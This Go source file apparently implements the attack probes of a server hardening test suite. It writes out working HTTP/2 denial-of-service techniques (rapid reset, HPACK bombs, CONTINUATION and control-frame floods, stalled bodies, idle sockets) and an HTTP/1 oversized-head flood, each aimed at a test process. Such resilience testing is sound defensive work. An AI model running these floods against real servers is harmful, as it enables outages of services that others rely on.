package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

const (
	floodBatch = 200
	// bombBytes needs HEADERS and 8 CONTINUATION frames. The entry, with its
	// 32 bytes of overhead, fills the default 4,096-byte dynamic table.
	bombBytes = 140_000
	bombName  = "x-bomb"
	bombValue = 4_096 - 32 - len(bombName)
	// largeListFields is how many fields of 33 bytes a large valid list adds.
	// It stays under the default limit of 64 KiB with about 2 KB on the wire.
	largeListFields = 1_800

	stallTick  = 5 * time.Second
	stallQuiet = 250 * time.Millisecond
	stallOpens = 5_000

	silentTCPSockets = 32
	silentTLSSockets = 8
	idleH2Conns      = 4
	http1LineBytes   = 8_192
	// Falcon refuses a request head of more than 1 MiB.
	http1HeadLimit  = 1 << 20
	http1NearLimit  = http1HeadLimit - 32<<10
	http1FloodLimit = http1HeadLimit + 64<<10

	// bombEnd is how long a connection that must end may outlast the
	// verdict of its bomb's stream.
	bombEnd = 500 * time.Millisecond
)

// attack is the hostile half of a probe. window ends with the attack window,
// or earlier at a limit; settle leaves requests sent inside it time for their
// verdicts. A probe returns its own facts; these are common to all.
type attack struct {
	run     *hardeningRun
	window  context.Context
	reopen  context.Context // ends attackReopenMargin before the window
	settle  context.Context
	stop    context.CancelCauseFunc
	release func()
	budget  *dialBudget

	connections []map[string]any
	misdirected int
	late        int
	dialErrors  []string

	// Set by stalled-bodies: while every slot was held, and after the last
	// stalled stream was released. lastRelease is 0 unless all of them were.
	held        interval
	lastRelease uint64
}

var hardeningProbes = map[string]func(*attack) (map[string]any, error){
	"rapid-reset":         flood(rapidReset),
	"malformed-flood":     flood(malformedFlood),
	"ping-flood":          flood(pingFlood),
	"settings-flood":      flood(settingsFlood),
	"priority-flood":      flood(priorityFlood),
	"window-update-flood": flood(windowUpdateFlood),
	"empty-data-flood":    flood(emptyDataFlood),
	"large-list-flood":    flood(largeListFlood),
	"hpack-bomb":          bombs(repeatBomb(bombBytes), true),
	"hpack-bomb-frame":    bombs(repeatBomb(maxFrameSize), false),
	"hpack-integer":       bombs(integerBomb(bombBytes), true),
	"stalled-bodies":      stalledBodies,
	"idle-sockets":        idleSockets,
	"http1-head-flood":    http1HeadFlood,
}

func newAttack(run *hardeningRun, limited context.Context) *attack {
	length := seconds(run.config.AttackS)
	base, stop := context.WithCancelCause(limited)
	window, endWindow := context.WithTimeout(base, length)
	reopen, endReopen := context.WithTimeout(window, length-attackReopenMargin)
	settle, endSettle := context.WithTimeout(limited, length+attackSettle)
	return &attack{
		run: run, window: window, reopen: reopen, settle: settle, stop: stop,
		release: func() { stop(nil); endReopen(); endWindow(); endSettle() },
		budget:  newDialBudget(attackMaxConnections, attackSpacing), connections: []map[string]any{},
	}
}

// stopped names the limit that ended the attack early, or nil.
func (a *attack) stopped() any {
	for _, limit := range []error{errRSSLimit, errDialLimit} {
		if errors.Is(context.Cause(a.window), limit) {
			return limit.Error()
		}
	}
	return nil
}

func (a *attack) facts() map[string]any {
	frames, bytes := uint64(0), uint64(0)
	for _, connection := range a.connections {
		if count, ok := connection["frames"].(uint64); ok {
			frames += count
		}
		bytes += connection["bytes"].(uint64)
	}
	if a.dialErrors == nil {
		a.dialErrors = []string{}
	}
	return map[string]any{
		"connections": a.connections, "frames": frames, "bytes": bytes,
		"misdirected_dials": a.misdirected, "late_connections": a.late, "dial_errors": a.dialErrors,
	}
}

// reopening bounds a flood's next connection. The first may take the whole
// window; a later one must be accepted before the margin.
func (a *attack) reopening() context.Context {
	if len(a.connections) == 0 {
		return a.window
	}
	return a.reopen
}

// dial runs connect until it succeeds, recording each failure. When ctx or
// the dial budget ends first, it waits for the window's end and returns false.
// A connection that was still on its way when ctx ended, or arrived after it,
// is closed and counted as late: too little time is left to judge it.
func (a *attack) dial(ctx context.Context, connect func(context.Context) (misdirected int, err error), discard func()) bool {
	for {
		misdirected, err := connect(ctx)
		a.misdirected += misdirected
		if ctx.Err() != nil {
			var dialing *connectFailure
			if err == nil {
				discard()
			}
			if err == nil || errors.As(err, &dialing) {
				a.late++
			}
			<-a.window.Done()
			return false
		}
		switch {
		case err == nil:
			return true
		case errors.Is(err, errDialLimit):
			a.stop(errDialLimit)
			return false
		}
		a.dialErrors = append(a.dialErrors, err.Error())
	}
}

func (a *attack) connect(ctx context.Context) *rawH2 {
	var conn *rawH2
	if !a.dial(ctx, func(ctx context.Context) (misdirected int, err error) {
		conn, misdirected, err = a.run.connectTo(ctx, a.run.attacked(), a.budget)
		return misdirected, err
	}, func() { conn.abandon() }) {
		return nil
	}
	return conn
}

var errNoAttack = errors.New("no attack traffic reached the attacked process")

// floodStep writes one batch of frames. The caller holds the write lock and
// flushes.
type floodStep func(c *rawH2) error

// flood keeps the attack window full: when the server ends the connection it
// records how, opens the next one and goes on. Connections that all ended
// before they took one batch are no attack.
func flood(start func(a *attack, facts map[string]any) floodStep) func(*attack) (map[string]any, error) {
	return func(a *attack) (map[string]any, error) {
		facts := map[string]any{}
		step := start(a, facts)
		attacked := false
		for a.window.Err() == nil {
			conn := a.connect(a.reopening())
			if conn == nil {
				break
			}
			release := context.AfterFunc(a.window, conn.abandon)
			for !conn.over() && a.window.Err() == nil {
				if conn.send(func() error { return step(conn) }) != nil {
					// The reader still holds whatever the server sent before it
					// closed, so let it meet the end first.
					select {
					case <-conn.ended:
					case <-time.After(time.Second):
					}
					break
				}
				attacked = true
			}
			release()
			a.connections = append(a.connections, conn.describe(a.run))
		}
		if !attacked {
			return nil, errNoAttack
		}
		return facts, nil
	}
}

// repeat makes a step of one frame, numbered from 1 over the whole attack.
func repeat(frame func(c *rawH2, n uint64) error) floodStep {
	n := uint64(0)
	return func(c *rawH2) error {
		for range floodBatch {
			n++
			c.frames++
			if err := frame(c, n); err != nil {
				return err
			}
		}
		return nil
	}
}

func rapidReset(a *attack, facts map[string]any) floodStep {
	block := requestBlock(a.run.attacked().address, kindUnary, 0)
	streams := uint64(0)
	facts["streams"] = &streams
	return repeat(func(c *rawH2, _ uint64) error {
		id := c.nextID
		c.nextID += 2
		streams++
		if err := c.headerFrames(id, block, true); err != nil {
			return err
		}
		return c.framer.WriteRSTStream(id, http2.ErrCodeCancel)
	})
}

// headerFlood sends complete requests with the blocks in turn, batch at a time.
func headerFlood(facts map[string]any, batch int, blocks ...[]byte) floodStep {
	streams := uint64(0)
	facts["streams"] = &streams
	return func(c *rawH2) error {
		for range batch {
			id := c.nextID
			c.nextID += 2
			block := blocks[streams%uint64(len(blocks))]
			streams++
			if err := c.headerFrames(id, block, true); err != nil {
				return err
			}
		}
		return nil
	}
}

func malformedFlood(_ *attack, facts map[string]any) floodStep {
	return headerFlood(facts, floodBatch, malformedBlock())
}

// malformedBlock is a request with a field that RFC 9113 §8.2.2 forbids.
func malformedBlock() []byte {
	var block bytes.Buffer
	encoder := hpack.NewEncoder(&block)
	for _, field := range [][2]string{{":method", "POST"}, {":scheme", "https"}, {":path", "/"}, {"te", "gzip"}} {
		_ = encoder.WriteField(hpack.HeaderField{Name: field[0], Value: field[1], Sensitive: true})
	}
	return block.Bytes()
}

// largeListFlood takes turns between a list just under the limit, one over it,
// and one over it in several frames. Each costs a server far more to decode than
// its bytes suggest, so a batch is one of each: a server that waits after each
// may not read floodBatch of them within the attack window.
func largeListFlood(a *attack, facts map[string]any) floodStep {
	address := a.run.attacked().address
	return headerFlood(facts, 3, largeListBlock(address), repeatBomb(maxFrameSize)(address, kindUnary), splitListBlock(address))
}

// splitListBlock costs a server the most to decode of the lists that we know keep
// the connection. It fills HEADERS and 8 CONTINUATION, the most that the servers
// take. Long Huffman-coded strings fill all fragments but the last. The first field
// is within the limit, and the second passes it at the start of the last fragment,
// the only one that may hold more. Fields of two bytes, each a new entry of the
// dynamic table, fill that one.
func splitListBlock(address string) []byte {
	const size, listLimit = 9 * maxFrameSize, 65_536
	block := append(requestBlock(address, kindUnary, 0), 0x40, 1, 'a', 0)
	block = appendHuffman(block, 1, listLimit-500)
	// "b" has 6 bits, so 4 of them take 3 bytes.
	half := (size - maxFrameSize + 20 - len(block)) / 2 * 4 / 3
	block = appendHuffman(block, half, half)
	if (size-len(block))%2 == 1 {
		block = append(block, 0x80|62)
	}
	return append(block, bytes.Repeat([]byte{0x40 | 62, 0x80}, (size-len(block))/2)...)
}

// appendHuffman adds a field, not indexed, whose name and value are "b" that many
// times. The encoder uses Huffman coding when that is shorter.
func appendHuffman(block []byte, name, value int) []byte {
	buffer := bytes.NewBuffer(block)
	field := hpack.HeaderField{Name: strings.Repeat("b", name), Value: strings.Repeat("b", value), Sensitive: true}
	_ = hpack.NewEncoder(buffer).WriteField(field)
	return buffer.Bytes()
}

// largeListBlock is a valid request that adds one short entry to the dynamic
// table and refers to it with one byte for each further field.
func largeListBlock(address string) []byte {
	block := append(requestBlock(address, kindUnary, 0), 0x40, 1, 'a', 0)
	return append(block, bytes.Repeat([]byte{0x80 | 62}, largeListFields)...)
}

func pingFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		var data [8]byte
		binary.BigEndian.PutUint64(data[:], n)
		return c.framer.WritePing(false, data)
	})
}

func settingsFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		return c.framer.WriteSettings(http2.Setting{ID: http2.SettingInitialWindowSize, Val: 65_535 + uint32(n%2)})
	})
}

func priorityFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		// Odd ids far above the identifying call's stream, all idle.
		id := uint32(n%(1<<20))*2 + 1_001
		return c.framer.WritePriority(id, http2.PriorityParam{StreamDep: 0, Weight: 1})
	})
}

func windowUpdateFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, _ uint64) error { return c.framer.WriteWindowUpdate(0, 1) })
}

// emptyDataFlood keeps one request open per connection. When the server ends
// that request but not the connection, it opens the next one.
func emptyDataFlood(a *attack, facts map[string]any) floodStep {
	block := requestBlock(a.run.attacked().address, kindUnary, 0)
	ends := map[string]int{}
	facts["stream_ends"] = ends
	var owner *rawH2
	var stream *rawStream
	return repeat(func(c *rawH2, _ uint64) error {
		if owner == c {
			select {
			case <-stream.done:
				result := stream.result(kindUnary)
				ends[strings.TrimSpace(result.outcome+" "+result.code)]++
				stream = nil
			default:
			}
		}
		if owner != c || stream == nil {
			owner, stream = c, c.register()
			if err := c.headerFrames(stream.id, block, false); err != nil {
				return err
			}
		}
		return c.framer.WriteData(stream.id, false, nil)
	})
}

// bombBlock encodes one hostile header block for a request.
type bombBlock func(address, kind string) []byte

// bombKinds is the order in which the bombs take turns.
var bombKinds = []string{kindUnary, kindFallback, kindGRPC}

// repeatBomb inserts one entry that fills the dynamic table, then refers to it
// with one byte per copy until the block has size bytes.
func repeatBomb(size int) bombBlock {
	return func(address, kind string) []byte {
		block := bytes.NewBuffer(requestBlock(address, kind, 0))
		block.WriteByte(0x40) // literal with incremental indexing, new name
		for _, text := range []string{bombName, strings.Repeat("b", bombValue)} {
			writeHPACKLength(block, len(text))
			block.WriteString(text)
		}
		// The newest dynamic entry has index 62.
		block.Write(bytes.Repeat([]byte{0x80 | 62}, size-block.Len()))
		return block.Bytes()
	}
}

// integerBomb ends a request's fields with an indexed field whose integer
// continues in every further byte and never ends. A decoder without a bound
// shifts an ever larger number for each of them.
func integerBomb(size int) bombBlock {
	return func(address, kind string) []byte {
		block := requestBlock(address, kind, 0)
		return append(block, bytes.Repeat([]byte{0xff}, size-len(block))...)
	}
}

// writeHPACKLength writes an RFC 7541 §5.1 integer with a 7-bit prefix, for a
// string that is not Huffman coded.
func writeHPACKLength(block *bytes.Buffer, length int) {
	if length < 127 {
		block.WriteByte(byte(length))
		return
	}
	block.WriteByte(127)
	length -= 127
	for ; length >= 128; length >>= 7 {
		block.WriteByte(byte(length&127) | 128)
	}
	block.WriteByte(byte(length))
}

// bombs sends one bomb a second, waits for its verdict and then makes a
// normal call. A bomb that must end its connection gets a connection of its
// own, and the call uses the next one. Otherwise every bomb and call share a
// connection while it lasts.
func bombs(block bombBlock, ends bool) func(*attack) (map[string]any, error) {
	return func(a *attack) (map[string]any, error) { return sendBombs(a, block, ends) }
}

func sendBombs(a *attack, block bombBlock, ends bool) (map[string]any, error) {
	address := a.run.attacked().address
	bombs := []map[string]any{}
	var conn *rawH2
	closeConn := func() (facts map[string]any) {
		if conn != nil {
			facts = conn.describe(a.run)
			a.connections = append(a.connections, facts)
			conn = nil
		}
		return facts
	}
	size := 0
	start := time.Now()
	for n := 0; a.window.Err() == nil; n++ {
		if conn != nil && conn.retired() {
			closeConn()
		}
		if conn == nil {
			if conn = a.connect(a.window); conn == nil {
				break
			}
		}
		release := context.AfterFunc(a.settle, conn.abandon)
		kind := bombKinds[n%len(bombKinds)]
		bomb := map[string]any{"kind": kind, "sent_ms": a.run.sinceAttack(monotonic()), "follow_up": nil}
		bombs = append(bombs, bomb)
		data := block(address, kind)
		size = len(data)
		stream, err := conn.open(data, nil, true)
		if err == nil {
			select {
			case <-stream.done:
			case <-a.settle.Done():
				conn.finish(stream.id, endTimeout, 0, monotonic())
			}
			<-stream.done
			verdict := stream.result(kind)
			bomb["verdict"], bomb["code"], bomb["status"] = verdict.outcome, verdict.code, verdict.status
			bomb["verdict_ms"] = milliseconds(verdict.end, verdict.start)
		} else {
			bomb["verdict"], bomb["code"], bomb["status"] = conn.lostOutcome(), "", 0
		}
		if ends {
			waited, cancel := context.WithTimeout(a.settle, bombEnd)
			select {
			case <-conn.ended:
			case <-waited.Done():
			}
			cancel()
			release()
			bomb["connection"] = closeConn()
			if a.settle.Err() == nil {
				next, misdirected, err := a.run.connectTo(a.settle, a.run.attacked(), a.budget)
				a.misdirected += misdirected
				if err != nil {
					a.dialErrors = append(a.dialErrors, err.Error())
					bomb["follow_up"] = map[string]any{"outcome": "no connection", "error": err.Error()}
				} else {
					conn = next
					release = context.AfterFunc(a.settle, conn.abandon)
				}
			}
		}
		if conn != nil && bomb["verdict"] != endTimeout && !conn.over() {
			follow := conn.call(a.settle, address)
			bomb["follow_up"] = map[string]any{
				"outcome": follow.outcome, "code": follow.code, "status": follow.status,
				"took_ms": milliseconds(follow.end, follow.start),
			}
		}
		release()
		pause(a.window, time.Until(start.Add(time.Duration(n+1)*time.Second)))
	}
	closeConn()
	if len(bombs) == 0 {
		return nil, errNoAttack
	}
	return map[string]any{"bombs": bombs, "block_bytes": size}, nil
}

// stalledBodies fills every admission slot of the attacked process with unary
// requests that never end, then sends each one byte every 5 seconds. A stream
// refused while the slots fill, because the sibling held one, is replaced;
// one released later is not.
func stalledBodies(a *attack) (map[string]any, error) {
	address, want, perConn := a.run.attacked().address, a.run.config.MaxRequests, a.run.config.MaxStreams
	if want < 1 || perConn < 1 {
		return nil, errors.New("stalled-bodies needs the request and stream limits")
	}
	var conns []*rawH2
	defer func() {
		for _, conn := range conns {
			a.connections = append(a.connections, conn.describe(a.run))
		}
	}()
	for len(conns)*perConn < want {
		conn := a.connect(a.window)
		if conn == nil {
			return nil, errNoAttack
		}
		conns = append(conns, conn)
	}

	type slot struct {
		conn   *rawH2
		stream *rawStream
	}
	block := requestBlock(address, kindUnary, 0)
	slots := make([]slot, want)
	opened, refused := 0, map[string]int{}
	open := func(index int) {
		conn := conns[index/perConn]
		stream, _ := conn.open(block, nil, false)
		slots[index] = slot{conn, stream}
		opened++
	}
	for index := range slots {
		open(index)
	}
	full := uint64(0)
	for last := monotonic(); a.window.Err() == nil && opened < stallOpens; pause(a.window, 5*time.Millisecond) {
		for index := range slots {
			select {
			case <-slots[index].stream.done:
				result := slots[index].stream.result(kindUnary)
				refused[strings.TrimSpace(result.outcome+" "+result.code)]++
				open(index)
				last = monotonic()
			default:
			}
		}
		if monotonic()-last > uint64(stallQuiet) {
			full = monotonic()
			break
		}
	}
	for pause(a.window, stallTick) {
		for _, slot := range slots {
			select {
			case <-slot.stream.done:
			default:
				_ = slot.conn.send(func() error {
					slot.conn.frames++
					return slot.conn.framer.WriteData(slot.stream.id, false, []byte{0})
				})
			}
		}
	}

	attackEnd := monotonic()
	streams, held := make([]map[string]any, len(slots)), 0
	firstRelease, lastRelease := attackEnd, uint64(0)
	for index, slot := range slots {
		select {
		case <-slot.stream.done:
			result := slot.stream.result(kindUnary)
			firstRelease, lastRelease = min(firstRelease, result.end), max(lastRelease, result.end)
			streams[index] = map[string]any{
				"released_after_ms": milliseconds(result.end, result.start),
				"kind":              result.outcome, "code": result.code, "status": result.status,
			}
		default:
			held++
			streams[index] = map[string]any{"released_after_ms": nil, "kind": "held", "code": "", "status": 0}
		}
	}
	facts := map[string]any{
		"streams": streams, "opened": opened, "refused_while_filling": refused, "held_at_end": held, "full_ms": nil,
	}
	if full > 0 {
		facts["full_ms"] = a.run.sinceAttack(full)
		a.held = interval{full, firstRelease}
	}
	if held == 0 {
		a.lastRelease = lastRelease
	}
	return facts, nil
}

// idleSockets opens sockets that never make progress and times how long the
// server keeps each. The HTTP/2 connections finish one request first, and
// their clock starts at its end.
func idleSockets(a *attack) (map[string]any, error) {
	address := a.run.attacked().address
	var mu sync.Mutex
	var waiting sync.WaitGroup
	sockets := []map[string]any{}
	watch := func(kind string, since uint64, wait func() (end string, at uint64)) {
		waiting.Go(func() {
			end, at := wait()
			socket := map[string]any{"kind": kind, "end": end, "closed_after_ms": nil}
			if a.window.Err() == nil {
				socket["closed_after_ms"] = milliseconds(at, since)
			} else {
				socket["end"] = "open"
			}
			mu.Lock()
			defer mu.Unlock()
			sockets = append(sockets, socket)
		})
	}
	for range idleH2Conns {
		conn := a.connect(a.window)
		if conn == nil {
			return nil, errNoAttack
		}
		since := monotonic()
		watch("http2", since, func() (string, uint64) {
			defer context.AfterFunc(a.window, conn.abandon)()
			<-conn.ended
			facts := conn.describe(a.run)
			mu.Lock()
			a.connections = append(a.connections, facts)
			mu.Unlock()
			return facts["end"].(string), conn.endedAt
		})
	}
	silent := func(kind string, count int, open func() (net.Conn, net.Conn, error)) error {
		for range count {
			since := monotonic()
			conn, socket, err := open()
			if err != nil {
				return err
			}
			watch(kind, since, func() (string, uint64) {
				defer context.AfterFunc(a.window, func() { socket.Close() })()
				_, err := io.Copy(io.Discard, conn)
				socket.Close()
				return describeClose(err), monotonic()
			})
		}
		return nil
	}
	err := silent("tcp", silentTCPSockets, func() (net.Conn, net.Conn, error) {
		conn, err := a.run.dialTCP(a.window, address)
		return conn, conn, err
	})
	if err == nil {
		err = silent("tls", silentTLSSockets, func() (net.Conn, net.Conn, error) {
			conn, err := a.run.dialTLS(a.window, address, http2.NextProtoTLS)
			if err != nil {
				return nil, nil, err
			}
			return conn, conn.NetConn(), nil
		})
	}
	if err != nil {
		a.stop(err)
	}
	<-a.window.Done()
	waiting.Wait()
	slices.SortStableFunc(sockets, func(a, b map[string]any) int {
		return strings.Compare(a["kind"].(string), b["kind"].(string))
	})
	return map[string]any{"sockets": sockets}, err
}

// http1HeadFlood proves both sides of the 1 MiB head limit. One complete head
// just under it must be served. Then each connection writes a head that never
// ends, up to a little over the limit, and reads the response meanwhile.
func http1HeadFlood(a *attack) (map[string]any, error) {
	var conn *tls.Conn
	var reader *bufio.Reader
	var opened uint64
	connect := func(ctx context.Context) bool {
		return a.dial(ctx, func(ctx context.Context) (misdirected int, err error) {
			opened = monotonic()
			conn, reader, misdirected, err = a.run.connectHTTP1(ctx, a.run.attacked(), a.budget)
			return misdirected, err
		}, func() { conn.NetConn().Close() })
	}
	if !connect(a.window) {
		return nil, errNoAttack
	}
	facts := map[string]any{"near_limit_head": nearLimitHead(a, conn, reader)}
	for a.window.Err() == nil && connect(a.reopening()) {
		connection := floodHead(a, conn, reader)
		connection["opened_ms"] = a.run.sinceAttack(opened)
		a.connections = append(a.connections, connection)
	}
	if len(a.connections) == 0 {
		return nil, errNoAttack
	}
	return facts, nil
}

// connectHTTP1 is connectTo over HTTP/1.1: the pid comes from a finished
// fallback request, and the connection stays open for the next one.
func (r *hardeningRun) connectHTTP1(ctx context.Context, process *hardeningProcess, budget *dialBudget) (*tls.Conn, *bufio.Reader, int, error) {
	for misdirected := 0; ; misdirected++ {
		if err := budget.take(ctx); err != nil {
			return nil, nil, misdirected, err
		}
		started := monotonic()
		conn, err := r.dialTLS(ctx, process.address, "http/1.1")
		if err != nil {
			return nil, nil, misdirected, dialFailure(started, err)
		}
		release := context.AfterFunc(ctx, func() { conn.NetConn().Close() })
		reader := bufio.NewReader(conn)
		status, pid, err := exchangeHTTP1(conn, reader, fmt.Appendf(nil, "%s\r\n", http1Request(process.address)))
		release()
		if err == nil && (status != 200 || pid == 0) {
			err = fmt.Errorf("identifying request got status %d", status)
		}
		if err == nil && pid == process.pid {
			return conn, reader, misdirected, nil
		}
		conn.NetConn().Close()
		if err != nil {
			return nil, nil, misdirected, dialFailure(started, err)
		}
	}
}

// http1Request is the fallback request's head without the final empty line.
func http1Request(address string) string {
	return fmt.Sprintf("GET %s HTTP/1.1\r\nhost: %s\r\n", fallbackPath, address)
}

// exchangeHTTP1 writes one complete request and reads its whole response,
// within the call deadline. A server may answer before it read the request, so
// a failed write still reads.
func exchangeHTTP1(conn *tls.Conn, reader *bufio.Reader, request []byte) (status, pid int, err error) {
	_ = conn.SetDeadline(time.Now().Add(callDeadline))
	defer conn.SetDeadline(time.Time{})
	_, writeErr := conn.Write(request)
	response, err := http.ReadResponse(reader, nil)
	if err != nil {
		return 0, 0, errors.Join(writeErr, err)
	}
	body, err := io.ReadAll(response.Body)
	return response.StatusCode, responsePID(kindFallback, body), errors.Join(writeErr, err)
}

var http1Line = "x-flood: " + strings.Repeat("a", http1LineBytes-len("x-flood: \r\n")) + "\r\n"

// nearLimitHead sends one complete request whose head is as close to
// http1NearLimit as whole lines allow, and closes the connection.
func nearLimitHead(a *attack, conn *tls.Conn, reader *bufio.Reader) map[string]any {
	defer conn.NetConn().Close()
	defer context.AfterFunc(a.window, func() { conn.NetConn().Close() })()
	head := []byte(http1Request(a.run.attacked().address))
	for len(head)+len(http1Line)+len("\r\n") <= http1NearLimit {
		head = append(head, http1Line...)
	}
	head = append(head, "\r\n"...)
	status, pid, err := exchangeHTTP1(conn, reader, head)
	facts := map[string]any{"bytes": len(head), "status": status, "pid": pid, "error": nil}
	if err != nil {
		facts["error"] = err.Error()
	}
	return facts
}

func floodHead(a *attack, conn *tls.Conn, reader *bufio.Reader) map[string]any {
	var status atomic.Int64
	var abandoned atomic.Bool
	abandon := func() {
		abandoned.Store(true)
		conn.NetConn().Close()
	}
	answered, ended := make(chan struct{}), make(chan struct{})
	var closed bool
	var endedAt uint64
	var endErr error
	go func() {
		defer close(ended)
		response, err := http.ReadResponse(reader, nil)
		if err == nil {
			status.Store(int64(response.StatusCode))
		}
		close(answered)
		if err == nil {
			_, err = io.Copy(io.Discard, reader)
		}
		closed, endedAt, endErr = !abandoned.Load(), monotonic(), err
	}()
	defer context.AfterFunc(a.settle, abandon)()
	defer context.AfterFunc(a.window, func() {
		if status.Load() == 0 {
			abandon()
		}
	})()

	written := 0
	flood := func(data string) bool {
		select {
		case <-answered:
			return false
		default:
		}
		n, err := io.WriteString(conn, data[:min(len(data), http1FloodLimit-written)])
		written += n
		return err == nil && written < http1FloodLimit
	}
	for going := flood(http1Request(a.run.attacked().address)); going; {
		going = flood(http1Line)
	}
	// The server may close some time after its response.
	select {
	case <-ended:
	case <-time.After(attackSettle):
		abandon()
		<-ended
	}
	conn.NetConn().Close()
	facts := map[string]any{"status": status.Load(), "bytes": uint64(written), "closed": closed, "end": "open"}
	if closed {
		facts["end"], facts["ended_ms"] = describeClose(endErr), a.run.sinceAttack(endedAt)
	}
	return facts
}
